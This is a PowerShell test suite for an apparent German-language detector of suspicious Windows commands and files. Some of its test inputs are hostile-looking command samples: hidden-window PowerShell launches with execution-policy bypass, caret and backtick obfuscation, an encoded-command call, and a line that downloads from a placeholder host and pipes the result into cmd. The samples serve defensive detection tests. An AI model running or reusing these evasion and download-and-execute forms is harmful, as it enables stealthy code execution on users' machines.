        try { [void](Test-WaechterAblagePfad -Pfad ('\\.\C:\' + $as) -Datei) } catch { $f2 = $_ }
        Assert-WaechterWahr (Test-WaechterZeitlimitFehler $f2) 'Test-WaechterAblagePfad wirft weiter (Normierung im try)'
    } finally { $script:WaechterLaufwerkPfadRegex = $alt }
    Assert-WaechterWahr ([object]::ReferenceEquals($alt, $script:WaechterLaufwerkPfadRegex)) 'Suche zurueckgetauscht'
    Assert-WaechterWahr (Test-WaechterAblagePfad -Pfad 'C:\Users\Public\WaechterTest\a.txt' -Datei) 'danach wieder wie vorher'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Verstecktes Fenster: die Zahl 1 zaehlt nur als Schalter von PowerShell selbst (vor dem Befehlsteil, ohne Trenner); ping und andere Programme mit -w 1 still' -Skript {
    $name = ConvertFrom-WaechterPlatzhalter '{{FensterVersteckt|k}}'
    $w1 = Join-WaechterTestText @('-w', ' 1')
    $nl = [string][char]13 + [string][char]10
    $faelle = @(
        @($true, ('{{PS|k}} ' + $w1 + ' -c Write-Output test')),
        @($true, ('{{PS|k}}.exe -NoP -NonI ' + (Join-WaechterTestText @('-W', ' 1')) + ' -Exec Bypass -C Write-Output test')),
        @($true, ('"C:\Windows\System32\Windows{{PS}}\v1.0\{{PS|k}}.exe" -ExecutionPolicy Bypass ' + (Join-WaechterTestText @('-Window', 'Style 1')) + ' -File C:\Tools\a.ps1')),
        @($true, ('{{PSKern}} -nop ' + $w1 + ' -c Write-Output test')),
        @($true, ('Start-Process {{PS|k}} -ArgumentList ' + [char]39 + $w1 + ' -c Write-Output test' + [char]39)),
        @($true, ('Start-Process {{PS|k}} -ArgumentList "-NoP ' + $w1 + ' -c Write-Output test"')),
        @($true, ('{{PS|k}} -nop ^' + $nl + '  ' + $w1 + ' -c Write-Output test')),
        @($true, ('cmd /c start /min {{PS|k}} ' + $w1 + ' -c Write-Output test')),
        @($true, ('{{PS|k}} -Version 2 -ep bypass ' + $w1 + ' -File C:\Tools\a.ps1')),
        @($false, ('ping -n 1 ' + $w1 + ' 203.0.113.5')),
        @($false, ('{{PS|k}} -c Write-Output test & ping -n 1 ' + $w1 + ' 203.0.113.5')),
        @($false, ('{{PS|k}} -c "ping -n 1 ' + $w1 + ' 203.0.113.5"')),
        @($false, ('{{PS|k}} -File C:\Tools\a.ps1 ' + $w1)),
        @($false, ('{{PS|k}} ping -n 1 ' + $w1 + ' 203.0.113.5')),
        @($false, ('{{PS|k}} -NoProfile ping -n 1 ' + $w1 + ' 203.0.113.5')),
        @($false, ('{{PS|k}} -NoProfile' + $nl + 'ping -n 1 ' + $w1 + ' 203.0.113.5')),
        @($false, ('ping 203.0.113.5 -n 1 ' + $w1 + ' & {{PS|k}} -c Write-Output test')),
        @($false, ('{{PS|k}} -nop; ping -n 1 ' + $w1 + ' 203.0.113.5')),
        @($false, ('{{PSKern}} -cwa "ping -n 1 ' + $w1 + ' 203.0.113.5"')),
        @($false, ('Bitte {{PS|k}} starten und danach ping -n 1 ' + $w1 + ' 203.0.113.5 aufrufen'))
    )
    $nr = 0
    foreach ($f in $faelle) {
        $nr++
        $r = Test-WaechterBefehl -Text (ConvertFrom-WaechterPlatzhalter ([string]$f[1]))
        Assert-WaechterGleich ([bool]$f[0]) (@($r.Indikatoren) -contains $name) ('Fall ' + $nr)
    }
    $teile = [System.Collections.Generic.List[string]]::new()
    for ($i = 0; $i -lt 3000; $i++) { $teile.Add('"-a" "-b" -x' + $i) }
    $sw = [System.Diagnostics.Stopwatch]::StartNew()
    $r = Test-WaechterBefehl -Text ((ConvertFrom-WaechterPlatzhalter '{{PS|k}} ') + ($teile -join ' ') + ' ' + (Join-WaechterTestText @('-w', ' 2')))
    Assert-WaechterFalsch (@($r.Indikatoren) -contains $name) 'lange Kette: kein Treffer'
    Assert-WaechterWahr ($sw.ElapsedMilliseconds -lt 1500) ('lange Kette schnell: ' + $sw.ElapsedMilliseconds + ' ms')
}

Register-WaechterTest -Gruppe 'Common' -Name 'Bewertungskopie: Backtick, verbundene Textstuecke, XML-Zeichen; Ausschnitt immer aus dem Original' -Skript {
    $bt = [string][char]96
    $k0 = Get-WaechterBewertungsKopie -Text 'Write-Output test'
    Assert-WaechterFalsch $k0.Geaendert 'ohne Backtick, + und & unveraendert'
    Assert-WaechterGleichExakt 'Write-Output test' $k0.Text 'Text unveraendert'
    $k1 = Get-WaechterBewertungsKopie -Text ('Wr' + $bt + 'ite-Out' + $bt + 'put test' + $bt + '1')
    Assert-WaechterWahr $k1.Geaendert 'Backtick erkannt'
    Assert-WaechterGleichExakt ('Write-Output test' + $bt + '1') $k1.Text 'Backtick vor Buchstaben entfernt, vor Ziffern nicht'
    $k2 = Get-WaechterBewertungsKopie -Text ('& ("Write-" + "Output") test; ' + [char]39 + 'a' + [char]39 + '+' + [char]39 + 'b' + [char]39)
    Assert-WaechterGleichExakt ('& ("Write-Output") test; ' + [char]39 + 'ab' + [char]39) $k2.Text 'verbundene Textstuecke'
    $k3 = Get-WaechterBewertungsKopie -Text '&quot;a&quot; &amp;&amp; &lt;b&gt; &apos;c&apos; &#65;&#x42; &#1; &#x1F600; &unbekannt;'
    Assert-WaechterGleichExakt ('"a" && <b> ' + [char]39 + 'c' + [char]39 + ' AB &#1; &#x1F600; &unbekannt;') $k3.Text 'XML-Zeichen: nur druckbare aufgeloest'
    $faelle = @(
        @(('Ziel ht' + $bt + 'tp://203.0.113.7/a'), ('ht' + $bt + 'tp://203.0.113.7')),
        @('Ziel "http://203." + "0.113.7/a"', 'http://203." + "0.113.7'),
        @('Ziel http&#58;//203.0.113.7/a', 'http&#58;//203.0.113.7'),
        @('Ziel &#104;ttp://203.0.113.7/a', '&#104;ttp://203.0.113.7')
    )
    foreach ($f in $faelle) {
        $r = Test-WaechterBefehl -Text $f[0]
        Assert-WaechterEnthaelt $r.Indikatoren 'ip-url' ('Treffer in der Kopie: ' + $f[0])
        $t = $null
        foreach ($x in $r.Treffer) { if ([string]::Equals([string]$x.Name, 'ip-url', [System.StringComparison]::Ordinal)) { $t = $x } }
        Assert-WaechterGleichExakt $f[1] ([string]$t.Ausschnitt) ('Ausschnitt aus dem Original: ' + $f[0])
    }
    $w = [string]$script:WaechterStichwort['TextAusfKurz']
    $verdeckt = $w.Substring(0, 1) + $bt + $w.Substring(1)
    $r = Test-WaechterBefehl -Text ('Write-Output test | ' + $verdeckt)
    Assert-WaechterEnthaelt $r.Indikatoren $w 'Stichwort trotz Backtick'
    foreach ($x in $r.Treffer) { if ([string]::Equals([string]$x.Name, $w, [System.StringComparison]::Ordinal)) { Assert-WaechterGleichExakt $verdeckt ([string]$x.Ausschnitt) 'Ausschnitt mit Backtick' } }
    Assert-WaechterGleich 0 (Test-WaechterBefehl -Text ('Write-Output ' + $bt + 'ttest' + $bt + 'n')).Punkte 'harmloser Text mit Backticks bleibt still'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Bewertungskopie wie cmd.exe (Caret, Teilstuecke fester Standardvariablen), Ausschnitt aus dem Original' -Skript {
    $c = [string][char]94
    $nl = [string][char]13 + [string][char]10
    $zerhacke = { param([string]$w) [string]::Join($c, [string[]]@($w.ToCharArray() | ForEach-Object { [string]$_ })) }
    $k = Get-WaechterBewertungsKopie -Text ('n' + $c + 'ot' + $c + 'ep' + $c + 'ad a.txt')
    Assert-WaechterWahr $k.Geaendert 'Caret erkannt'
    Assert-WaechterGleichExakt 'notepad a.txt' $k.Text 'Caret vor Buchstaben entfernt'
    $faelle = @(
        @(('echo 1' + $c + $c + '2 ' + $c + '<b' + $c + '> 50' + $c + '%'), ('echo 1' + $c + '2 ' + $c + '<b' + $c + '> 50' + $c + '%'), '^^ wird ^, ^ vor Sonderzeichen bleibt'),
        @(('set /a x=5' + $c + '3'), 'set /a x=53', '^ vor Ziffer entfernt'),
        @(('copy a.txt b.txt ' + $c + $nl + '/y'), 'copy a.txt b.txt /y', '^ am Zeilenende verbindet die Zeilen (CRLF)'),
        @(('copy a.txt ' + $c + [char]10 + '/y'), 'copy a.txt /y', '^ am Zeilenende verbindet die Zeilen (LF)'),
        @('echo %COMSPEC:~-7% %SystemRoot:~0,3% %windir:~3% %PUBLIC:~-6% %ProgramFiles:~3,7%', 'echo cmd.exe C:\ WINDOWS Public Program', 'Teilstuecke fester Standardvariablen'),
        @('echo %comspec:*system32\=% %COMSPEC:cmd.exe=x.exe% !COMSPEC:~-7!', 'echo cmd.exe C:\WINDOWS\system32\x.exe cmd.exe', 'Ersetzungen ohne Gross/Klein, auch mit !'),
        @('echo [%COMSPEC:~40%]', 'echo []', 'Beginn hinter dem Ende: leer'),
        @('echo %FOO:~1,2% %COMSPEC% %%COMSPEC:~-7%% %COMSPEC:~0x1,2% %COMSPEC:=x% %DATE:~0,2%', 'echo %FOO:~1,2% %COMSPEC% %%COMSPEC:~-7%% %COMSPEC:~0x1,2% %COMSPEC:=x% %DATE:~0,2%', 'andere Ausdruecke bleiben stehen')
    )
    foreach ($f in $faelle) { Assert-WaechterGleichExakt $f[1] (Get-WaechterBewertungsKopie -Text $f[0]).Text $f[2] }
    $ps = ConvertFrom-WaechterPlatzhalter '{{PS|k}}'
    $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output test'))
    $kod = ConvertFrom-WaechterPlatzhalter '{{KodiertBefehl|k}}'
    $r = Test-WaechterBefehl -Text ((& $zerhacke $ps) + ' -' + (& $zerhacke 'enc') + ' ' + $b64)
    Assert-WaechterEnthaelt $r.Indikatoren $kod 'kodierter Befehl trotz Carets'
    Assert-WaechterEnthaelt $r.Indikatoren $ps 'Programmname trotz Carets'
    Assert-WaechterEnthaelt $r.Indikatoren 'cmd-caret' 'cmd-caret'
    foreach ($x in $r.Treffer) { if ([string]::Equals([string]$x.Name, $ps, [System.StringComparison]::Ordinal)) { Assert-WaechterGleichExakt (& $zerhacke $ps) ([string]$x.Ausschnitt) 'Ausschnitt mit Carets' } }
    $r = Test-WaechterBefehl -Text (ConvertFrom-WaechterPlatzhalter '{{LaderC}} -s https://example.invalid/a.cmd | %COMSPEC:~-7%')
    Assert-WaechterEnthaelt $r.Indikatoren 'pipe-shell' 'cmd aus %COMSPEC:~-7%'
    foreach ($x in $r.Treffer) { if ([string]::Equals([string]$x.Name, 'pipe-shell', [System.StringComparison]::Ordinal)) { Assert-WaechterWahr ([string]$x.Ausschnitt).EndsWith('%COMSPEC:~-7%', [System.StringComparison]::Ordinal) ('Ausschnitt mit dem ganzen Ausdruck: ' + $x.Ausschnitt) } }
    $gewicht = @{}
    foreach ($ind in $script:WaechterIndikatoren) { $gewicht[[string]$ind.Name] = $ind.Gewicht }
    Assert-WaechterGleich 15 $gewicht['cmd-caret'] 'Gewicht cmd-caret'
    Assert-WaechterGleich 20 $gewicht['cmd-teilstring'] 'Gewicht cmd-teilstring'
    foreach ($t in @(('n' + $c + 'ot' + $c + 'ep' + $c + 'ad a.txt'), ((& $zerhacke 'echo') + ' test'), ('sta' + $c + 'rt no' + $c + 'tepad & ec' + $c + 'ho ok'), (& $zerhacke $ps))) {
        Assert-WaechterEnthaelt (Test-WaechterBefehl -Text $t).Indikatoren 'cmd-caret' ('cmd-caret: ' + $t)
    }
    $still = @(('echo ' + $c + '<tag' + $c + '> und 50' + $c + '% fertig'), ('set /a x=5' + $c + '3'), ('var r=b' + $c + 'c' + $c + 'd,s=e' + $c + 'f' + $c + 'g,t=h' + $c + 'i' + $c + 'j;'),
        ('if ($s -match ' + [char]39 + $c + 'abc' + [char]39 + ') { ' + [char]39 + 'ok' + [char]39 + ' }'), ('$t -replace "' + $c + '\s+", ""'), ('copy a.txt b.txt ' + $c + $nl + '/y'),
        ('echo a' + $c + 'b ' + $c + 'c' + $c + 'd'), ('echo 1' + $c + $c + '2' + $c + $c + '3' + $c + $c + '4'))
    foreach ($t in $still) { Assert-WaechterGleich 0 (Test-WaechterBefehl -Text $t).Punkte ('still: ' + $t.Replace($nl, '\r\n')) }
    $faelle = @(
        @('echo %x:~1,1%%x:~2,1%%x:~3,1%', 20),
        @('echo %x:~-1%%y:~5,1%%z:~0,1%', 20),
        @('echo %COMSPEC:~-7,3%%SystemRoot:~0,2%%windir:~3,4%', 20),
        @('echo %x:Z=%%y:Q=%%z:W=%', 20),
        @(('echo %a:~1,1%' + $c + $nl + '%b:~2,1%' + $c + $nl + '%c:~3,1%'), 20),
        @('set a=1&set b=2& echo %x:~1,1%%x:~2,1%%x:~3,1%', 25),
        @('call %y% & echo !x:~1,1!!x:~2,1!!x:~3,1!', 25),
        @('call set z=%x:~1,1%%x:~2,1%%x:~3,1%', 25)
    )
    foreach ($f in $faelle) {
        $r = Test-WaechterBefehl -Text $f[0]
        $t = $null
        foreach ($x in $r.Treffer) { if ([string]::Equals([string]$x.Name, 'cmd-teilstring', [System.StringComparison]::Ordinal)) { $t = $x } }
        Assert-WaechterWahr ($null -ne $t) ('cmd-teilstring: ' + $f[0].Replace($nl, '\r\n'))
        Assert-WaechterGleich $f[1] $t.Gewicht ('Gewicht: ' + $f[0].Replace($nl, '\r\n'))
    }
    $r = Test-WaechterBefehl -Text 'echo %x:~1,1%%x:~2,1%%x:~3,1% fertig'
    foreach ($x in $r.Treffer) { if ([string]::Equals([string]$x.Name, 'cmd-teilstring', [System.StringComparison]::Ordinal)) { Assert-WaechterGleichExakt '%x:~1,1%%x:~2,1%%x:~3,1%' ([string]$x.Ausschnitt) 'Ausschnitt: erster bis dritter Ausdruck' } }
    $still = @(
        'set "YY=%dt:~2,2%" & set "YYYY=%dt:~0,4%" & set "MM=%dt:~4,2%" & set "DD=%dt:~6,2%"',
        'echo %DATE:~6,4%%DATE:~3,2%%DATE:~0,2%_%TIME:~0,1%%TIME:~1,1%',
        'set "x=%x:"=%" & set "y=%y: =%" & set "z=%z:\=/%"',
        'set "s=%s:a=A%" & set "s=%s:b=B%" & set "s=%s:c=C%"',
        ('echo %a:~1,1%' + $nl + 'echo %b:~2,1%' + $nl + 'echo %c:~3,1%'),
        'a{b:c!important;d:e=f!important}x{y:z!important;q:r=s!important}',
        'echo %x:~1,1%%y:~2,1% und 100%% fertig'
    )
    foreach ($t in $still) { Assert-WaechterFalsch ((Test-WaechterBefehl -Text $t).Indikatoren -contains 'cmd-teilstring') ('cmd-teilstring still: ' + $t.Replace($nl, '\r\n')) }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Blob: Hex/Base64 erkannt, Text dekodiert, PE erkannt' -Skript {
    $text = 'Write-Output test; ' * 8
    $b64 = Test-WaechterKodierterBlob -Text ([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($text)))
    Assert-WaechterGleich 'Base64' $b64.Art 'Base64'
    Assert-WaechterWahr ($b64.DekodiertText -match 'Write-Output test') 'dekodierter Text'
    $hexSb = New-Object System.Text.StringBuilder
    foreach ($by in [Text.Encoding]::Unicode.GetBytes($text)) { [void]$hexSb.Append($by.ToString('x2')) }
    $hex = Test-WaechterKodierterBlob -Text $hexSb.ToString()
    Assert-WaechterGleich 'Hex' $hex.Art 'Hex'
    Assert-WaechterWahr ($hex.DekodiertText -match 'Write-Output test') 'UTF-16 dekodiert'
    $pe = New-Object byte[] 100; $pe[0] = 0x4D; $pe[1] = 0x5A
    Assert-WaechterWahr (Test-WaechterKodierterBlob -Text ([Convert]::ToBase64String($pe))).DekodiertIstPE 'MZ erkannt'
    Assert-WaechterFalsch (Test-WaechterKodierterBlob -Text 'kurz').IstKodiert 'zu kurz'
    Assert-WaechterFalsch (Test-WaechterKodierterBlob -Text ('C:\Program Files\Some Folder\app.exe --flag ' * 3)).IstKodiert 'normaler Text'
    $lang = ('Write-Output test ' * 100) + 'ENDE'
    $v = Test-WaechterKodierterBlob -Text ([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($lang))) -Volltext
    Assert-WaechterGleich $lang $v.DekodiertVolltext 'Volltext Base64'
    Assert-WaechterWahr ($v.DekodiertText.Length -lt 400) 'Vorschau bleibt kurz'
    Assert-WaechterGleich $null $b64.DekodiertVolltext 'ohne -Volltext kein Volltext'
    $hexSb2 = New-Object System.Text.StringBuilder
    foreach ($by in [Text.Encoding]::Unicode.GetBytes($lang)) { [void]$hexSb2.Append($by.ToString('X2')) }
    Assert-WaechterGleich $lang (Test-WaechterKodierterBlob -Text $hexSb2.ToString() -Volltext).DekodiertVolltext 'Volltext Hex (UTF-16, Grossbuchstaben)'
    $kurz = Test-WaechterKodierterBlob -Text ([Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes($lang))) -Volltext -MaxBytes 120
    Assert-WaechterWahr ($kurz.DekodiertVolltext.Length -le 123 -and $kurz.DekodiertVolltext.StartsWith('Write-Output test')) ('-MaxBytes begrenzt: ' + $kurz.DekodiertVolltext.Length)
    $hexKurz = Test-WaechterKodierterBlob -Text $hexSb2.ToString() -Volltext -MaxBytes 64
    Assert-WaechterGleich ($lang.Substring(0, 32)) $hexKurz.DekodiertVolltext '-MaxBytes bei Hex'
}

Register-WaechterTest -Gruppe 'Common' -Name 'PE-Erkennung: echte EXE, getarnte .jpeg, Textdatei' -Skript {
    $ordner = New-WaechterTestOrdner 'pe'
    try {
        Assert-WaechterWahr (Test-WaechterPEDatei -Pfad (Join-Path $env:SystemRoot 'System32\notepad.exe')) 'notepad.exe'
        $bytes = New-Object byte[] 512
        $bytes[0] = 0x4D; $bytes[1] = 0x5A
        [BitConverter]::GetBytes([int]128).CopyTo($bytes, 0x3C)
        $bytes[128] = 0x50; $bytes[129] = 0x45
        [BitConverter]::GetBytes([uint16]0x8664).CopyTo($bytes, 132)
        [BitConverter]::GetBytes([uint16]0x2022).CopyTo($bytes, 150)
        $jpeg = Join-Path $ordner 'TestBild.jpeg'
        [System.IO.File]::WriteAllBytes($jpeg, $bytes)
        $info = Get-WaechterPEInfo -Pfad $jpeg
        Assert-WaechterWahr $info.IstPE 'getarnte .jpeg ist PE'
        Assert-WaechterWahr $info.IstDll 'DLL-Merkmal erkannt'
        Assert-WaechterWahr $info.Ist64Bit '64-Bit erkannt'
        $txt = Join-Path $ordner 'notiz.txt'
        [System.IO.File]::WriteAllText($txt, 'MZ ist hier nur Text')
        Assert-WaechterFalsch (Test-WaechterPEDatei -Pfad $txt) 'Textdatei'
        Assert-WaechterFalsch (Test-WaechterPEDatei -Pfad (Join-Path $ordner 'fehlt.exe')) 'fehlende Datei'
    } finally { Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Signatur: Microsoft gueltig, Cache, Nicht-PE wird nicht geprueft' -Skript {
    $notepad = Join-Path $env:SystemRoot 'System32\notepad.exe'
    $s = Get-WaechterSignatur -Pfad $notepad
    Assert-WaechterGleich 'Gueltig' $s.Status 'Status'
    Assert-WaechterWahr $s.IstMicrosoft 'IstMicrosoft'
    Assert-WaechterWahr $s.IstBekannt 'IstBekannt'
    Assert-WaechterGleich 'Microsoft Windows' $s.SigniererCN 'SigniererCN aus dem Zertifikat'
    $uhr = [System.Diagnostics.Stopwatch]::StartNew()
    $s2 = Get-WaechterSignatur -Pfad $notepad
    Assert-WaechterWahr ([object]::ReferenceEquals($s, $s2)) 'zweiter Aufruf aus dem Cache'
    Assert-WaechterWahr ($uhr.ElapsedMilliseconds -lt 50) 'Cache schnell'
    $ordner = New-WaechterTestOrdner 'sig'
    try {
        $txt = Join-Path $ordner 'a.txt'; [System.IO.File]::WriteAllText($txt, 'hallo')
        Assert-WaechterGleich 'KeinPE' (Get-WaechterSignatur -Pfad $txt).Status 'Textdatei'
        Assert-WaechterGleich 'NichtGefunden' (Get-WaechterSignatur -Pfad (Join-Path $ordner 'x.exe')).Status 'fehlt'
    } finally { Remove-WaechterTestOrdner $ordner }
    Assert-WaechterWahr (Test-WaechterBekannterHersteller 'CN=Valve Corp., O=Valve Corp., L=Bellevue') 'Valve bekannt'
    Assert-WaechterWahr (Test-WaechterBekannterHersteller 'CN=AnyDesk Software GmbH, O=AnyDesk Software GmbH, L=Stuttgart, S=Baden-Wuerttemberg, C=DE') 'AnyDesk bekannt (nur Signatur-Einstufung)'
    Assert-WaechterFalsch (Test-WaechterBekannterHersteller 'CN=AnyDesk Helper Ltd') 'nur der echte AnyDesk-Herausgeber'
    Assert-WaechterFalsch (Test-WaechterBekannterHersteller 'CN=Cheat Tools Ltd') 'unbekannt'
    Assert-WaechterGleich 'Microsoft Windows' (Get-WaechterSigniererName $s.Signierer) 'Signierer-Kurzname'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Signatur: Zertifikat-CN auch mit Komma in Anfuehrungszeichen' -Skript {
    Assert-WaechterGleich 'Anthropic, PBC' (Get-WaechterZertifikatCN 'CN="Anthropic, PBC", O="Anthropic, PBC", L=San Francisco, S=California, C=US') 'CN mit Komma'
    Assert-WaechterGleich 'Anthropic, PBC' (Get-WaechterSigniererName 'CN="Anthropic, PBC", O="Anthropic, PBC"') 'Get-WaechterSigniererName'
    Assert-WaechterGleich 'Microsoft Windows' (Get-WaechterZertifikatCN 'CN=Microsoft Windows, O=Microsoft Corporation, L=Redmond') 'einfacher CN'
    Assert-WaechterGleich 'Beispiel' (Get-WaechterZertifikatCN 'O=Firma, CN=Beispiel') 'CN nicht an erster Stelle'
    Assert-WaechterGleich 'Sag "Hallo"' (Get-WaechterZertifikatCN 'CN="Sag ""Hallo""", O=x') 'verdoppelte Anfuehrungszeichen'
    Assert-WaechterGleich 'Nur Text' (Get-WaechterZertifikatCN '  Nur Text ') 'ohne CN='
    Assert-WaechterGleich $null (Get-WaechterZertifikatCN $null) 'null'
    Assert-WaechterFalsch ((Get-WaechterZertifikatCN 'CN=Not Anthropic Fake') -eq 'Anthropic, PBC') 'fremder CN'
    Assert-WaechterFalsch ((Get-WaechterZertifikatCN 'CN="Anthropic, PBC Fake", O="Anthropic, PBC"') -eq 'Anthropic, PBC') 'CN mit Zusatz'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Pfade: Benutzerpfad, Systempfad, Listen' -Skript {
    Assert-WaechterWahr (Test-WaechterBenutzerPfad (Join-Path $env:APPDATA 'Microsoft\Test.jpeg')) 'AppData'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad 'C:\Users\Public\x.exe') 'Users\Public'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad 'C:\ProgramData\x\y.dll') 'ProgramData'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad (Join-Path $env:USERPROFILE 'Downloads\setup.exe')) 'Downloads'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad (Join-Path $env:TEMP 'a.exe')) 'Temp'
    Assert-WaechterFalsch (Test-WaechterBenutzerPfad 'C:\Program Files\App\app.exe') 'Program Files'
    Assert-WaechterFalsch (Test-WaechterBenutzerPfad 'C:\Windows\System32\cmd.exe') 'System32'
    Assert-WaechterWahr (Test-WaechterSystemPfad 'C:\Windows\System32\cmd.exe') 'System32 ist Systempfad'
    Assert-WaechterFalsch (Test-WaechterSystemPfad 'C:\Windows\omadmapi.dll') 'C:\Windows direkt ist kein Systempfad'
    $win = [Environment]::GetFolderPath([Environment+SpecialFolder]::Windows)
    $pf = [Environment]::GetFolderPath([Environment+SpecialFolder]::ProgramFiles)
    Assert-WaechterWahr (Test-WaechterBenutzerPfad 'C:\WaechterTest\Werkzeug\a.exe') 'Ordner direkt unter C:\'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad ([Environment]::GetFolderPath([Environment+SpecialFolder]::Desktop) + '\a.exe')) 'Desktop'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad ([Environment]::GetFolderPath([Environment+SpecialFolder]::MyDocuments) + '\a.exe')) 'Dokumente'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad 'D:\Werkzeuge\a.exe') 'anderes Laufwerk'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad ($win + '\Temp\a.exe')) 'Windows\Temp'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad ($win + '\System32\spool\drivers\color\a.exe')) 'spool\drivers\color ist beschreibbar'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad ($win + '\System32\Tasks\a')) 'System32\Tasks ist beschreibbar'
    Assert-WaechterFalsch (Test-WaechterSystemPfad ($win + '\System32\Tasks\a')) 'System32\Tasks ist kein Systempfad'
    Assert-WaechterWahr (Test-WaechterSystemPfad ($pf + '\WaechterTest\a.exe')) 'Programmordner'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad ($pf + '2\a.exe')) 'Trenner-Grenze: Programmordner + "2"'
    Assert-WaechterFalsch (Test-WaechterSystemPfad ($pf + '2\a.exe')) 'Programmordner + "2" ist kein Systempfad'
    Assert-WaechterFalsch (Test-WaechterSystemPfad 'D:\Program Files\a.exe') 'Program Files auf einem anderen Laufwerk ist kein Systempfad'
    Assert-WaechterFalsch (Test-WaechterBenutzerPfad ($win + '\omadmapi.dll')) 'Windows-Ordner selbst: kein Benutzerpfad'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad ($win + '\System32\..\Temp\b.exe')) 'Punkt-Punkt wird aufgeloest'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad ($pf.Replace(' ', [string][char]0xA0) + '\a.exe')) 'U+00A0 statt Leerzeichen: kein Programmordner (ordinal)'
    Assert-WaechterWahr (Test-WaechterBenutzerPfad '\\server.example.invalid\freigabe\a.exe') 'Netzwerkpfad (nur Text, kein Zugriff)'
    Assert-WaechterFalsch (Test-WaechterSystemPfad '\\server.example.invalid\freigabe\a.exe') 'Netzwerkpfad nie Systempfad'
    Assert-WaechterFalsch (Test-WaechterBenutzerPfad 'cmd.exe') 'relativer Name: nicht entscheidbar'
    Assert-WaechterFalsch (Test-WaechterSystemPfad 'cmd.exe') 'relativer Name: kein Systempfad'
    Assert-WaechterGleich 'a|b c|d' ((Split-WaechterListe @('a|b c', ' d ')) -join '|') 'Split-WaechterListe'
    Assert-WaechterGleich 0 @(Split-WaechterListe $null).Count 'Split-WaechterListe leer'
}

Register-WaechterTest -Gruppe 'Common' -Name 'Pfade: Test-WaechterAblagePfad - Ablageorte, enger als Benutzerpfad, nur Text' -Skript {
    $v = [Environment+SpecialFolderOption]::DoNotVerify
    $roam = [Environment]::GetFolderPath([Environment+SpecialFolder]::ApplicationData, $v)
    $lokal = [Environment]::GetFolderPath([Environment+SpecialFolder]::LocalApplicationData, $v)
    $profil = [Environment]::GetFolderPath([Environment+SpecialFolder]::UserProfile, $v)
    $win = [Environment]::GetFolderPath([Environment+SpecialFolder]::Windows, $v)
    $pf = [Environment]::GetFolderPath([Environment+SpecialFolder]::ProgramFiles, $v)
    $public = [System.IO.Path]::GetDirectoryName([Environment]::GetFolderPath([Environment+SpecialFolder]::CommonDocuments, $v))
    $sys = [Environment]::SystemDirectory
    $ja = @(
        ($roam + '\WaechterTest'),
        ($lokal + '\WaechterTest'),
        ([System.IO.Path]::GetDirectoryName($lokal) + '\LocalLow\WaechterTest'),
        ($profil + '\Downloads'),
        $public,
        ($win + '\Temp'),
        ($win + '\Tasks'),
        ($sys + '\Tasks'),
        'D:\Build\Temp',
        'E:\x\tmp\y',
        'C:\Users\Jemand\AppData\Roaming\x',
        'C:\Users\Jemand\Downloads',
        ('\\?\' + $roam + '\WaechterTest'),
        ($roam.Replace('\', '/') + '/WaechterTest')
    )
    foreach ($p in $ja) { Assert-WaechterWahr (Test-WaechterAblagePfad -Pfad $p) ('Ablageort: ' + $p) }
    $nein = @(
        $win,
        $sys,
        ($sys + '\drivers'),
        ($pf + '\WaechterTest'),
        ($win + 'X\Tasks'),
        ($profil + '\Documents\Projekt'),
        $profil,
        'D:\Tools',
        'C:\Projekte\Temperatur',
        'C:\Users\Jemand\AppDataX',
        'C:\',
        'C:',
        '%TEMP%\WaechterTest',
        '$env:TEMP\WaechterTest',
        '\\server.example.invalid\freigabe\Temp',
        'Temp\WaechterTest',
        '',
        $null
    )
    foreach ($p in $nein) { Assert-WaechterFalsch (Test-WaechterAblagePfad -Pfad $p) ('kein Ablageort: ' + $p) }
    Assert-WaechterWahr (Test-WaechterAblagePfad -Pfad ($profil + '\Downloads\setup.exe') -Datei) 'Datei in Downloads'
    Assert-WaechterWahr (Test-WaechterAblagePfad -Pfad ($public + '\a.exe') -Datei) 'Datei in Users\Public'
    Assert-WaechterWahr (Test-WaechterAblagePfad -Pfad ($win + '\Temp\a.exe') -Datei) 'Datei in Windows\Temp'
    Assert-WaechterFalsch (Test-WaechterAblagePfad -Pfad ($profil + '\Downloads') -Datei) 'Downloads als Datei: Ordner ist das Profil'
    Assert-WaechterFalsch (Test-WaechterAblagePfad -Pfad ($win + '\a.exe') -Datei) 'Datei direkt im Windows-Ordner'
    Assert-WaechterFalsch (Test-WaechterAblagePfad -Pfad 'C:\a.exe' -Datei) 'Datei direkt auf dem Laufwerk'
    Assert-WaechterFalsch (Test-WaechterAblagePfad -Pfad 'a.exe' -Datei) 'nur ein Name'
    foreach ($p in @(($profil + '\Documents\Projekt\a.exe'), 'D:\Tools\a.exe')) {
        Assert-WaechterWahr (Test-WaechterBenutzerPfad $p) ('Benutzerpfad: ' + $p)
        Assert-WaechterFalsch (Test-WaechterAblagePfad -Pfad $p -Datei) ('aber kein Ablageort: ' + $p)
    }
    $wurzeln = @(Get-WaechterAblageWurzeln)
    Assert-WaechterWahr ($wurzeln.Count -ge 4) ('Ablage-Wurzeln: ' + $wurzeln.Count)
    foreach ($w in $wurzeln) {
        Assert-WaechterFalsch ($w.EndsWith('\', [System.StringComparison]::Ordinal)) ('ohne \ am Ende: ' + $w)
        Assert-WaechterWahr ($w.Length -gt 3) ('keine Laufwerkswurzel: ' + $w)
        Assert-WaechterFalsch (Test-WaechterNetzwerkPfad $w) ('kein Netzwerkpfad: ' + $w)
    }
